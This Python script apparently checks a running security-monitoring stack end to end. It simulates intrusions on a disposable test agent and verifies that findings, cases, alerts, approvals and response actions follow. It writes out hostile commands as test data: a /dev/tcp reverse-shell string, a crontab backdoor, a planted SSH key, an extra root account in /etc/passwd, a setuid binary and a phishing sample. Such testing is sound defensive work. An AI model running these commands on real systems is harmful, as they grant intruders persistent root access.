#!/usr/bin/env python3
"""Does every main feature really do its job? Asked of a RUNNING stack, from the outside.

A test suite says that the parts are right. This says that the whole works: it does on a throwaway
agent what an intruder does, presses nothing, and waits for the finding, the score, the case, the
alert, the e-mail and the containment request. Then it uses every other feature as a person would.

It writes attacks, cases and accounts, so it is for a copy: scripts/feature-check.sh makes one,
runs this, and removes it. Standard library only.

    python scripts/feature-check.py --project vyrexcheck --api http://127.0.0.1:28000 --mail http://127.0.0.1:28025
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import struct
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
import uuid
from concurrent.futures import ThreadPoolExecutor

A = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
A.add_argument("--project", required=True, help="the compose project of the copy")
A.add_argument("--api", required=True)
A.add_argument("--mail", help="Mailpit's address, when it runs")
A.add_argument("--password", default="vyrex", help="of the demonstration accounts")
A.add_argument("--out", help="write the results here as JSON")
A.add_argument("--only", nargs="*", help="some of: itself detection sensors scans decoys exposure watch rules cases hunts respond defense answers people")
A.add_argument("--ingest-token", default="change_me_agent_token", help="INGEST_AGENT_TOKEN of the copy")
args = A.parse_args()

RUN = uuid.uuid4().hex[:6]
RESULTS: list[dict] = []
_tokens: dict[str, str] = {}
AGENT, HOST = "agent-001", "vyrex-agent-01"


# ------------------------------------------------------------------ talking to it --
def raw(method: str, path: str, body=None, token: str | None = None, base: str | None = None, timeout: float = 60):
    h = {"Content-Type": "application/json"} | ({"Authorization": "Bearer " + token} if token else {})
    r = urllib.request.Request((base or args.api) + path, method=method, headers=h, data=None if body is None else json.dumps(body).encode())
    try:
        with urllib.request.urlopen(r, timeout=timeout) as f:
            code, data = f.status, f.read()
    except urllib.error.HTTPError as e:
        code, data = e.code, e.read()
    try:
        return code, json.loads(data)
    except ValueError:
        return code, data.decode("utf8", "replace")


def call(method: str, path: str, body=None, user: str = "analyst"):
    if user not in _tokens:
        code, d = raw("POST", "/auth/login", {"username": user, "password": args.password})
        if code != 200:
            sys.exit(f"{user} cannot sign in: {code} {d}")
        _tokens[user] = d["token"]
    return raw(method, path, body, _tokens[user])


def get(path: str, user: str = "analyst"):
    code, d = call("GET", path, user=user)
    if code != 200:
        raise AssertionError(f"GET {path}: {code} {str(d)[:200]}")
    return d


def do(method: str, path: str, body=None, user: str = "analyst"):
    code, d = call(method, path, body, user)
    if code not in (200, 201, 202):
        raise AssertionError(f"{method} {path}: {code} {str(d)[:300]}")
    return d


def on_host(script: str) -> str:
    r = subprocess.run(["docker", "exec", "-u", "0", f"{args.project}-agent-1", "sh", "-c", script], capture_output=True, text=True, timeout=60)
    return (r.stdout + r.stderr).strip()


def sensor_log(volume: str, name: str, line: dict) -> None:
    """Append one line to a sensor's log, as the sensor would."""
    subprocess.run(["docker", "run", "--rm", "-i", "-u", "0", "--network", "none", "-v", f"{args.project}_{volume}:/w", "--entrypoint", "sh", f"{args.project}-agent",
                    "-c", f"cat >> /w/{name}"], input=json.dumps(line) + "\n", text=True, check=True, timeout=60, capture_output=True)


# ---------------------------------------------------------------------- recording --
_out = threading.local()


def say(line: str) -> None:
    _out.lines.append(line)


def check(area: str, what: str, ok, detail="", seconds: float | None = None) -> bool:
    RESULTS.append({"area": area, "check": what, "ok": bool(ok), "detail": str(detail)[:400], "seconds": None if seconds is None else round(seconds, 1)})
    t = "" if seconds is None else f"  {seconds:.1f} s"
    say(f"  {'pass' if ok else 'FAIL'}  {what}{t}" + ("" if ok else f"\n        {str(detail)[:400]}"))
    return bool(ok)


def wait(area: str, what: str, look, limit: float, since: float | None = None):
    """Look until it is there. The time counts from `since`: the attack, not the moment of asking."""
    since = since or time.monotonic()
    last = "nothing yet"
    first = True
    while first or time.monotonic() - since < limit:
        first, seen = False, None
        try:
            seen = look()
        except AssertionError as e:
            last = str(e)
        if seen:
            check(area, what, True, seconds=time.monotonic() - since)
            return seen
        time.sleep(0.7)
    check(area, what, False, f"not there after {limit:.0f} s ({last})")
    return None


def refused(area: str, what: str, method: str, path: str, body=None, user: str = "analyst", codes=(400, 401, 403, 404, 409, 422, 429)):
    code, d = call(method, path, body, user)
    check(area, what, code in codes, f"{code} {str(d)[:200]}")


def findings(**want):
    rows = get("/findings?limit=1000")
    rows = rows if isinstance(rows, list) else rows.get("items") or rows.get("findings") or []
    return [f for f in rows if all((f.get(k) or "").startswith(v[:-1]) if isinstance(v, str) and v.endswith("*") else f.get(k) == v for k, v in want.items())]


def fresh(before: dict, *words: str):
    """Findings on the agent that are new, or were seen again, and name one of these words."""
    return [f for f in findings(asset_id=HOST) if before.get(f["id"]) != f["last_seen"] and any(w in json.dumps(f).lower() for w in words)]


def now_known() -> dict:
    return {f["id"]: f["last_seen"] for f in findings(asset_id=HOST)}


# --------------------------------------------------------------------- the checks --
def itself() -> None:
    """Attack, press nothing."""
    a = "by itself"
    ch = do("POST", "/alert-channels", {"name": f"duty officer {RUN}", "type": "email", "target": f"duty-{RUN}@site.local"}, "admin")
    pb = [p for p in get("/playbooks") if p["trigger"] == "attack_seen"]
    if not pb:
        do("PATCH", "/playbooks/pb-c2-contain", {"trigger": "attack_seen", "enabled": True}, "admin")
    before = now_known()
    cases_before = {i["id"]: i for i in get("/incidents")}
    asked_before = {x["id"] for x in get("/actions")}
    port = 20000 + int(RUN, 16) % 40000          # its own command, so its own finding
    t = time.monotonic()
    on_host("""(sh -c "sleep 45; : bash -i >& /dev/tcp/10.0.0.1/%d 0>&1" >/dev/null 2>&1 &)
               echo "* * * * * root /tmp/x" >> /etc/crontab
               mkdir -p /root/.ssh && echo "ssh-ed25519 AAAAevil intruder" >> /root/.ssh/authorized_keys""" % port)
    shell = wait(a, "a reverse shell on the agent becomes a finding", lambda: fresh(before, f"/dev/tcp/10.0.0.1/{port}"), 60, t)
    wait(a, "a planted SSH key becomes a finding", lambda: fresh(before, "authorized_keys"), 60, t)
    wait(a, "a changed crontab becomes a finding", lambda: fresh(before, "cron"), 60, t)
    if not shell:
        return
    fid = shell[0]["id"]
    wait(a, "it gets a risk score", lambda: any(f["id"] == fid and f.get("risk_score") is not None for f in findings(asset_id=HOST)), 60, t)
    case = wait(a, "a case is open for the machine", lambda: [i for i in get("/incidents") if HOST in i["title"] and i["status"] in ("open", "in_progress")
                                                             and i["finding_count"] > (cases_before.get(i["id"]) or {"finding_count": 0})["finding_count"]], 60, t)
    if case:
        path = f"/incidents/{case[0]['id']}"
        d = get(path)
        check(a, "with the reverse shell in it, a deadline, first tasks and what to look for",
              any(f["id"] == fid for f in d["findings"]) and d["sla_due"] and get(path + "/tasks") and get(path + "/observables") is not None, str(d)[:300])
    wait(a, "an alert is raised", lambda: [n for n in get("/notifications?limit=100") if n["kind"] == "attack_seen" and n["ref_id"] == str(fid)], 60, t)
    if args.mail:
        wait(a, "the duty officer gets an e-mail", lambda: [m for m in raw("GET", "/api/v1/messages?limit=200", base=args.mail)[1]["messages"]
                                                            if any(f"duty-{RUN}@" in r["Address"] for r in m["To"])], 60, t)
    wait(a, "a playbook asks to cut the machine off, and waits for two people",
         lambda: [x for x in get("/actions") if x["id"] not in asked_before and x["agent_id"] == AGENT and x["status"] == "pending_approval"], 60, t)
    d = get("/automation/duty")
    check(a, "VYREX reports its own duties without a problem", d["on"] and d["alive"], d.get("problems"))
    do("PATCH", f"/alert-channels/{ch['id']}", {"enabled": False}, "admin")


def detection() -> None:
    a = "detection"
    t = time.monotonic()
    before = now_known()
    on_host("""echo "helper:x:0:0::/root:/bin/sh" >> /etc/passwd; cp /bin/sleep /tmp/xmrig; (/tmp/xmrig 45 >/dev/null 2>&1 &)
               cp /bin/true /usr/local/bin/tool-%s; chmod u+s /usr/local/bin/tool-%s""" % (RUN, RUN))
    new = lambda *words: (lambda: fresh(before, *words))      # noqa: E731
    wait(a, "a second root account", new("passwd"), 60, t)
    wait(a, "a coin miner", new("xmrig", "miner"), 60, t)
    wait(a, "a program that runs as root for everyone", new("setuid", "suid", "/usr/local/bin/tool-" + RUN), 90, t)
    rows = findings()
    check(a, "known holes are found from the package list", any(f.get("cve_id") for f in rows), len(rows))
    wait(a, "and nothing stays without a score", lambda: not [f for f in findings() if f.get("risk_score") is None], 40)


def sensors() -> None:
    a = "sensors"
    now = time.strftime("%Y-%m-%dT%H:%M:%S.000000+0000", time.gmtime())
    ip = on_host("hostname -i").split()[0]
    sid = 9_000_000 + int(RUN, 16) % 900_000
    t = time.monotonic()
    sensor_log("suricata_logs", "eve.json", {"timestamp": now, "event_type": "alert", "src_ip": "203.0.113.66", "src_port": 40000, "dest_ip": ip, "dest_port": 22, "proto": "TCP",
                                             "alert": {"signature": f"ET SCAN check {RUN}", "signature_id": sid, "category": "Attempted Recon", "severity": 1, "action": "allowed"}})
    f = wait(a, "a Suricata alert becomes a finding", lambda: findings(rule_id=f"ids.{sid}"), 60, t)
    if f:
        check(a, "it names the machine that was attacked, not the sensor", f[0]["asset_id"] == HOST, f[0]["asset_id"])
    t = time.monotonic()
    sensor_log("falco_logs", "events.json", {"time": now, "hostname": HOST, "rule": f"Shell in container {RUN}", "priority": "Critical", "source": "syscall",
                                             "output": "A shell was spawned in a container", "tags": ["mitre_execution", "T1059"], "output_fields": {"proc.cmdline": "bash", "user.name": "root"}})
    f = wait(a, "a Falco alert becomes a finding", lambda: [x for x in findings(source_tool="falco") if RUN in x["title"]], 60, t)
    if f:
        check(a, "with the machine, the severity and the technique", (f[0]["asset_id"], f[0]["severity"], f[0].get("attack")) == (HOST, "CRITICAL", "T1059"), f[0])


def watch() -> None:
    a = "watch list"
    n = int(RUN[:2], 16)
    ip, domain = f"198.51.100.{n % 250 + 1}", f"bad-{RUN}.example"
    now = time.strftime("%Y-%m-%dT%H:%M:%S.000000+0000", time.gmtime())
    own = on_host("hostname -i").split()[0]
    # Seen BEFORE anyone watches for it.
    sensor_log("suricata_logs", "eve.json", {"timestamp": now, "event_type": "alert", "src_ip": own, "src_port": 40001, "dest_ip": ip, "dest_port": 443, "proto": "TCP",
                                             "alert": {"signature": "informational", "signature_id": 1, "category": "", "severity": 4, "action": "allowed"}})
    time.sleep(6)
    do("POST", "/intel/watchlist", {"value": ip, "reason": f"check {RUN}"})
    t = time.monotonic()
    f = wait(a, "a new address is also looked for in the past", lambda: findings(rule_id=f"ioc.{ip}"), 60, t)
    if f:
        check(a, "on the machine that talked to it", f[0]["asset_id"] == HOST, f[0]["asset_id"])
    do("POST", "/intel/watchlist", {"value": f"hxxp://{domain.replace('.', '[.]')}/x"})
    check(a, "a defanged address is understood", any(w["value"] == domain for w in get("/intel/watchlist")))
    t = time.monotonic()
    subprocess.run(["docker", "run", "--rm", "-i", "-u", "0", "--network", "none", "-v", f"{args.project}_zeek_logs:/w", "--entrypoint", "sh", f"{args.project}-agent", "-c", "cat >> /w/dns.log"],
                   input=json.dumps({"ts": time.time(), "uid": "C" + RUN, "id.orig_h": own, "id.orig_p": 5353, "id.resp_h": "10.0.0.53", "id.resp_p": 53, "proto": "udp",
                                     "query": f"login.{domain}"}) + "\n", text=True, check=True, timeout=60, capture_output=True)
    wait(a, "a name under a watched domain is caught", lambda: findings(rule_id=f"ioc.{domain}"), 60, t)
    wait(a, "each sighting is recorded", lambda: [s for s in get("/intel/sightings") if s["indicator"] in (ip, domain)], 20)
    refused(a, "this machine itself cannot be watched for", "POST", "/intel/watchlist", {"value": "127.0.0.1"})
    names = get("/intel/attribution")
    check(a, "no attacker is named that nobody named", "TA-Phoenix" not in json.dumps(names), names)


def rules() -> None:
    a = "detection rules"
    refused(a, "a rule that is no rule is refused", "POST", "/detection-rules", {"name": "x", "severity": "high", "logic": "garbage that is not a rule"})
    r = do("POST", "/detection-rules", {"name": f"Check {RUN}", "severity": "high", "logic": f'CommandLine contains "marker-{RUN}"'})
    wait(a, "a rule written in the console runs", lambda: any(x.get("id") == r["id"] and x["state"] == "running" for x in get("/detection-rules")), 40)
    t = time.monotonic()
    on_host(f'(sh -c "sleep 30; : marker-{RUN}" >/dev/null 2>&1 &)')
    wait(a, "and finds what it describes", lambda: findings(rule_id=f"sigma.site.{r['id']}*") or [f for f in findings(source_tool="sigma") if f"Check {RUN}" in f["title"]], 60, t)
    all_rules = get("/detection-rules")
    check(a, "the page lists the rules that run", sum(x["state"] == "running" for x in all_rules) > 50, len(all_rules))
    do("DELETE", f"/detection-rules/{r['id']}")


def cases() -> None:
    a = "cases"
    some = [f["id"] for f in findings()[:2]]
    i = do("POST", "/incidents", {"title": f"Check {RUN}", "severity": "high", "finding_ids": some})["id"]
    tid = do("POST", f"/incidents/{i}/tasks", {"title": "Check outbound traffic"})["id"]
    do("PATCH", f"/tasks/{tid}", {"status": "done"})
    do("POST", f"/incidents/{i}/observables", {"type": "ip", "value": "198.51.100.77", "is_ioc": True})
    do("PATCH", f"/incidents/{i}", {"status": "in_progress", "assignee": "analyst"})
    d = get(f"/incidents/{i}")
    check(a, "findings, tasks, observables, owner and status are kept", (len(d["findings"]), get(f"/incidents/{i}/tasks")[0]["status"], d["status"], d["assignee"]) == (len(some), "done", "in_progress", "analyst"), d)
    check(a, "the timeline and the report are written", get(f"/incidents/{i}/timeline") and get(f"/incidents/{i}/report"))
    refused(a, "a status that does not exist is refused", "PATCH", f"/incidents/{i}", {"status": "banana"})
    f = some[0]
    refused(a, "a risk cannot be accepted until yesterday", "POST", f"/findings/{f}/triage", {"status": "risk_accepted", "note": "check", "risk_accepted_until": "2020-01-01"})
    n = get("/reports/" + str(do("POST", "/reports", {"type": "posture"})["id"]))["content"]["kpis"]["open_findings"]
    do("POST", f"/findings/{f}/triage", {"status": "false_positive", "note": "check"})
    m = get("/reports/" + str(do("POST", "/reports", {"type": "posture"})["id"]))["content"]["kpis"]["open_findings"]
    check(a, "a closed finding is no longer counted as open", m == n - 1, f"{n} -> {m}")
    do("POST", f"/findings/{f}/triage", {"status": "open", "note": "check"})
    do("PATCH", f"/incidents/{i}", {"status": "resolved"})


def hunts() -> None:
    a = "hunts"
    ids = {k: do("POST", "/hunts", {"name": f"{k} {RUN}", "artifact": art, "query": q, "target": AGENT})["id"] for k, art, q in (
        ("processes", "processes", None), ("listening ports", "listening_ports", None), ("files", "file_search", "/etc/pass*"), ("nothing to find", "file_search", f"/nowhere-{RUN}/*"))}
    for k, i in ids.items():
        r = wait(a, f"a hunt for {k} is answered", lambda i=i: (lambda h: h if h["status"] == "completed" else None)(get(f"/hunts/{i}")), 40)
        if r and k != "nothing to find" and k != "listening ports":
            check(a, f"with rows ({k})", r["results"] and r["results"][0]["rows"], r)
    refused(a, "a query that reaches out is refused", "POST", "/hunts", {"name": "x", "artifact": "osquery", "query": "select * from curl where url='http://x'"})


def respond() -> None:
    a = "response"
    inc = do("POST", "/incidents", {"title": f"Response check {RUN}", "severity": "high"})["id"]
    on_host(f"useradd -m guest{RUN} 2>/dev/null; echo guest{RUN}:Check-{RUN}-pw | chpasswd; cp /bin/sleep /tmp/evil{RUN}; (/tmp/evil{RUN} 600 >/dev/null 2>&1 &); mkdir -p /watch; echo bad > /watch/evil{RUN}; sleep .3")
    pid = on_host(f'for p in /proc/[0-9]*; do [ "$(readlink $p/exe 2>/dev/null)" = /tmp/evil{RUN} ] && basename $p; done').split()[:1]
    refused(a, "a request that names no process is refused at once", "POST", f"/incidents/{inc}/actions", {"agent_id": AGENT, "action_type": "process_kill", "params": {}})
    done: dict[str, int] = {}

    def two_people(kind: str, params: dict, proof, text: str) -> None:
        row = do("POST", f"/incidents/{inc}/actions", {"agent_id": AGENT, "action_type": kind, "params": params})
        aid = done[kind] = row["id"]
        if row.get("warning"):
            check(a, f"{kind}: the agent can do it", False, row["warning"])
        if kind == "process_kill":
            refused(a, "the person who asked may not approve", "POST", f"/actions/{aid}/approve", {})
        do("POST", f"/actions/{aid}/approve", {}, "approver")
        if kind == "process_kill":
            refused(a, "one person may not approve twice", "POST", f"/actions/{aid}/approve", {}, "approver")
        do("POST", f"/actions/{aid}/approve", {}, "approver2")
        t = time.monotonic()
        look = lambda: next((x for x in get("/actions") if x["id"] == aid and x["status"] not in ("approved", "pending_approval", "dispatched")), None)      # noqa: E731
        r = wait(a, f"{kind} is carried out after the second approval", look, 30, t)
        if r:
            check(a, text, r["status"] == "completed" and proof(), r)

    two_people("process_kill", {"pid": int(pid[0]) if pid else 0}, lambda: not on_host(f"[ -d /proc/{pid[0]} ] && grep -v ' Z ' /proc/{pid[0]}/stat"), "the process is gone")
    two_people("file_quarantine", {"path": f"/watch/evil{RUN}"}, lambda: "No such" in on_host(f"ls /watch/evil{RUN}"), "the file is gone")
    two_people("file_restore", {"reverses": done["file_quarantine"]}, lambda: on_host(f"cat /watch/evil{RUN}") == "bad", "and comes back unchanged")
    two_people("user_disable", {"user": f"guest{RUN}"}, lambda: "!" in on_host(f"grep ^guest{RUN}: /etc/shadow | cut -d: -f2"), "the account is locked")
    two_people("user_enable", {"reverses": done["user_disable"]}, lambda: "!" not in on_host(f"grep ^guest{RUN}: /etc/shadow | cut -d: -f2"), "and opened again")
    two_people("network_isolate", {}, lambda: "vyrex_isolate" in on_host("nft list tables"), "the machine is cut off")
    two_people("network_release", {"reverses": done["network_isolate"]}, lambda: "vyrex_isolate" not in on_host("nft list tables"), "and connected again")
    v = get("/response/audit/verify")
    check(a, "the audit chain is whole", v.get("ok"), v)


def defense() -> None:
    a = "autonomous defense"
    h = get("/defense/health", "admin")
    broken = [c for c in h["checks"] if c["needed"] and c["ok"] is False]
    check(a, "every link of the chain is there", not broken, broken)
    code, r = call("POST", "/defense/drill", {"agent_id": AGENT}, "admin")
    if not check(a, "a fire drill starts", code == 200, f"{code} {r}"):
        return
    x = wait(a, "it is over", lambda: next((x for x in get("/defense/drills", "admin") if x["passed"] is not None), None), 100, time.monotonic())
    if x:
        check(a, "a marker on the machine became a block in its firewall", x["passed"], x["problem"], x["event_to_action_s"])


def scans() -> None:
    a, host = "scans", f"scanned-{RUN}"
    hole = {"VulnerabilityID": "CVE-2021-44228", "PkgName": "log4j-core", "InstalledVersion": "2.14.1", "FixedVersion": "2.15.0", "Severity": "CRITICAL", "Title": "Log4Shell"}
    secret = {"RuleID": "aws-access-key-id", "Title": "AWS Access Key ID", "Severity": "CRITICAL", "StartLine": 3, "Match": "AKIA****", "Category": "AWS"}
    def report(*results):
        return json.dumps({"SchemaVersion": 2, "ArtifactName": "shop:1.2", "Results": list(results)})
    def on(tool="trivy"):
        return [f for f in findings(asset_id=host) if f["source_tool"] == tool]
    t = time.monotonic()
    do("POST", "/scans", {"asset_id": host, "report": report({"Target": "app.jar", "Vulnerabilities": [hole]}, {"Target": "/app/.env", "Secrets": [secret]})})
    if wait(a, "a Trivy report becomes findings", lambda: len(on()) == 2, 30, t):
        wait(a, "with scores", lambda: all(f.get("risk_score") is not None for f in on()), 60, t)
        check(a, "known exploited, from our own mirror", any(f.get("kev") for f in on()), on())
    do("POST", "/scans", {"asset_id": host, "report": json.dumps({"template-id": "exposed-panel", "info": {"name": "Admin panel open to all", "severity": "high"}, "host": f"http://{host}:8080", "matched-at": f"http://{host}:8080/admin"})})
    wait(a, "a Nuclei result lands on the machine it names", lambda: on("nuclei"), 30)
    do("POST", "/scans", {"asset_id": host, "report": report({"Target": "/app/.env", "Secrets": [secret]})})
    wait(a, "a hole the next scan no longer finds is closed", lambda: next((f for f in findings(asset_id=host, cve_id="CVE-2021-44228") if f.get("triage_status") == "resolved"), None), 30)
    check(a, "and what it still finds stays open", any((f.get("triage_status") or "open") == "open" for f in on()), on())
    refused(a, "a file that is no report is refused", "POST", "/scans", {"asset_id": host, "report": "hello"})


def decoys() -> None:
    a = "decoys"
    mine = lambda: [d for d in get("/defense/decoys", "admin") if d.get("host_id") == HOST]
    got = wait(a, "the agent planted decoys", lambda: [d for d in mine() if d["state"] == "armed"], 90)
    if not got:
        return
    path = got[0]["path"]
    before, t = now_known(), time.monotonic()
    on_host(f"echo '# seen' >> {path}")
    wait(a, "touching one becomes a finding", lambda: fresh(before, "decoy"), 60, t)
    d = wait(a, "and the list says so", lambda: next((d for d in mine() if d["path"] == path and d["state"] == "tripped"), None), 30, t)
    if d:
        code, _ = call("POST", f"/defense/decoys/{d['id']}/rearm", {}, "admin")
        check(a, "it can be watched again", code == 200, code)


def exposure() -> None:
    """Three machines that talk to each other, one reachable from the internet, one that matters most."""
    a = "exposure"
    web, app, base = (f"{n}-{RUN}" for n in ("web", "app", "base"))
    ips = {web: "10.77.0.1", app: "10.77.0.2", base: "10.77.0.3"}
    flows = [{"host_id": x, "hostname": x, "local_ip": ips[x], "remote_ip": ips[y], "remote_port": port, "direction": "outbound", "proto": "tcp", "count": 4}
             for x, y, port in ((web, app, 8080), (app, base, 5432), (base, web, 443))]
    subprocess.run(["docker", "run", "--rm", "-i", "--network", f"{args.project}_default", "-v", f"{sys.path[0]}/../certs/ca.crt:/certs/ca.crt:ro",
                    "-v", f"{sys.path[0]}/../certs/agent-001.crt:/certs/agent-001.crt:ro", "-v", f"{sys.path[0]}/../certs/agent-001.key:/certs/agent-001.key:ro",
                    "-e", f"INGEST_AGENT_TOKEN={args.ingest_token}", "--entrypoint", "sh", f"{args.project}-fake-producer", "-c",
                    "cat > /tmp/f.json && python produce.py --scenario /tmp/f.json --url https://ingest-edge:8443/v1/telemetry"],
                   input=json.dumps(flows), text=True, check=True, timeout=90, capture_output=True)
    for h in (web, app, base):
        do("POST", "/scans", {"asset_id": h, "report": json.dumps({"SchemaVersion": 2, "ArtifactName": h, "Results": [{"Target": h, "Vulnerabilities": [
            {"VulnerabilityID": "CVE-2021-44228", "PkgName": "log4j-core", "InstalledVersion": "2.14.1", "Severity": "CRITICAL"}]}]})})
    if not wait(a, "the three machines are known", lambda: {web, app, base} <= {x["host_id"] for x in get("/assets")}, 60):
        return
    refused(a, "a viewer may not say what a machine is worth", "PATCH", f"/assets/{base}", {"criticality": 1}, "viewer")
    do("PATCH", f"/assets/{web}", {"internet_exposed": True, "environment": "prod"})
    do("PATCH", f"/assets/{base}", {"criticality": 1.0, "criticality_rationale": "holds every customer"})
    p = wait(a, "a way in from the internet to the important machine is found", lambda: next((x for x in get("/exposure/paths").get("paths") or [] if base in json.dumps(x)), None), 150)
    if p:
        check(a, "through the machine between them", app in json.dumps(p), p)
    used = get(f"/assets/{base}/dependents")
    check(a, "who depends on it is known", any(app in json.dumps(u) for u in used.get("used_by") or []), used)
    plan = get("/fix-plan")
    check(a, "the fix plan names what to do first", plan.get("jobs") and plan["jobs"][0].get("commands") is not None, plan)


def answers() -> None:
    a = "answers"
    for q, part in (("which hosts have log4shell?", "CVE-2021-44228"), ("how many critical findings are there?", None), ("what should I patch first?", None)):
        d = do("POST", "/ask", {"question": q})
        check(a, f'"{q}"', d.get("answered", True) and (part is None or part in json.dumps(d)), d)
    check(a, "search finds a hole and an event", get("/search?q=log4j") and get("/logs/search?q=sshd") is not None)
    for kind in ("posture", "compliance", "executive"):
        i = do("POST", "/reports", {"type": kind})["id"]
        v = get(f"/reports/{i}/verify")
        check(a, f"the {kind} report is signed and checks out", v["intact"] and all(n["signature_ok"] for n in v["numbers"]), v)
    e = get("/reports/" + str(do("POST", "/reports", {"type": "executive"})["id"]))["content"]
    check(a, "exploited holes lower the posture score", e["kpis"]["kev"] == 0 or e["posture_score"] <= 100 - 8 * min(e["kpis"]["kev"], 12), e)
    check(a, "the port scanner stays inside the site", "private" in str(call("POST", "/toolkit/port-scan", {"target": "8.8.8.8"})[1]))
    d = do("POST", "/toolkit/port-scan", {"target": "10.255.255.254"})
    check(a, "a machine that is not there is not called safe", d["assessment"]["posture"] == "UNKNOWN", d)
    good = "From: Library <library@giki.edu.pk>\nTo: s@giki.edu.pk\nSubject: Your loan expires\nAuthentication-Results: mx.giki.edu.pk; spf=pass; dkim=pass; dmarc=pass\n\nDear Sir, sign in at https://library.giki.edu.pk to renew."
    bad = "From: IT <help@gikl.edu.pk>\nTo: s@giki.edu.pk\nSubject: Mailbox\nAuthentication-Results: mx.giki.edu.pk; spf=fail; dkim=none; dmarc=fail\nContent-Type: text/html\n\n<a href='http://evil.example/x'>https://portal.giki.edu.pk</a>"
    v = [do("POST", "/toolkit/email", {"raw": x})["verdict"] for x in (good, bad)]
    check(a, "the e-mail check tells a real notice from phishing", v == ["no sign", "phishing"], v)
    log = "\n".join(f"Dec 27 10:00:{i:02} web sshd[1]: Failed password for root from 203.0.113.9 port {i} ssh2" for i in range(20))
    v = [do("POST", "/toolkit/log", {"text": x})["severity"] for x in (log.splitlines()[0], log, log + "\nDec 27 10:01:00 web sshd[1]: Accepted password for root from 203.0.113.9 port 99 ssh2")]
    check(a, "the log check tells a typing mistake from guessing, and guessing from a break-in", v == ["low", "high", "critical"], v)
    d = get("/entity/cve/CVE-2099-99999")
    check(a, "a CVE that does not exist is not described", d["known"] is False and not d["meta"], d)


def _totp(secret: str, at: float) -> str:
    h = hmac.new(base64.b32decode(secret + "=" * (-len(secret) % 8)), struct.pack(">Q", int(at // 30)), hashlib.sha1).digest()
    o = h[-1] & 15
    return f"{(struct.unpack('>I', h[o:o + 4])[0] & 0x7FFFFFFF) % 10 ** 6:06d}"


def people() -> None:
    a = "accounts"
    u, pw = f"check-{RUN}", f"Check-Password-{RUN}!"
    do("POST", "/users", {"username": u, "password": pw}, "admin")
    me = {"username": u, "password": pw}
    check(a, "a new account can sign in, and only read", raw("POST", "/auth/login", me)[1].get("role") == "viewer")
    refused(a, "a weak password is refused", "POST", "/users", {"username": u + "2", "password": "123"}, "admin")
    refused(a, "an analyst may not make accounts", "POST", "/users", {"username": u + "3", "password": pw})
    code, d = call("POST", f"/users/{u}/role-requests", {"role": "analyst", "reason": "check"}, "admin")
    if check(a, "a role is asked for", code in (200, 201), d):
        refused(a, "and not granted by the one who asked", "POST", f"/role-requests/{d['id']}/approve", {}, "admin")
    secret = raw("POST", "/auth/mfa/enroll", me)[1].get("secret", "")
    ok = secret and raw("POST", "/auth/mfa/confirm", me | {"otp": _totp(secret, time.time())})[0] == 200
    check(a, "a second factor is enrolled", ok)
    check(a, "and then needed", raw("POST", "/auth/login", me)[0] != 200 and raw("POST", "/auth/login", me | {"otp": _totp(secret, time.time() + 30)})[0] == 200)
    codes = [raw("POST", "/auth/login", {"username": u, "password": "wrong"})[0] for _ in range(12)]
    check(a, "guessing a password is stopped", 429 in codes, codes)


AREAS = {"itself": itself, "detection": detection, "sensors": sensors, "scans": scans, "decoys": decoys, "exposure": exposure, "watch": watch, "rules": rules, "cases": cases, "hunts": hunts,
         "respond": respond, "defense": defense, "answers": answers, "people": people}


# One after another, except that the areas inside a group do not touch each other.
# "people" comes last: it guesses passwords, and the sign-in then refuses this address for a while.
GROUPS = [["itself"], ["detection", "sensors", "watch", "rules", "hunts"], ["scans", "decoys", "exposure"], ["respond"], ["defense", "answers"], ["cases"], ["people"]]


def run_area(name: str) -> list[str]:
    _out.lines = []
    say(f"\n{name}: {(AREAS[name].__doc__ or '').strip()}".rstrip(": "))
    try:
        AREAS[name]()
    except Exception as e:  # noqa: BLE001 - one broken feature must not hide the others
        check(name, "ran to the end", False, f"{type(e).__name__}: {e}")
    return _out.lines


def main() -> int:
    started = time.monotonic()
    for u in ("admin", "analyst", "approver", "approver2", "viewer"):
        call("GET", "/auth/me", user=u)
    for group in GROUPS:
        names = [n for n in group if not args.only or n in args.only]
        with ThreadPoolExecutor(max_workers=3) as pool:
            for lines in pool.map(run_area, names):
                print("\n".join(lines), flush=True)
    bad = [r for r in RESULTS if not r["ok"]]
    print(f"\n{len(RESULTS) - len(bad)} of {len(RESULTS)} checks passed in {time.monotonic() - started:.0f} s." + ("" if not bad else " Failed:"))
    for r in bad:
        print(f"  {r['area']}: {r['check']}")
    if args.out:
        with open(args.out, "w") as f:
            json.dump({"at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "passed": len(RESULTS) - len(bad), "checks": RESULTS}, f, indent=1)
    return 1 if bad else 0


if __name__ == "__main__":
    sys.exit(main())
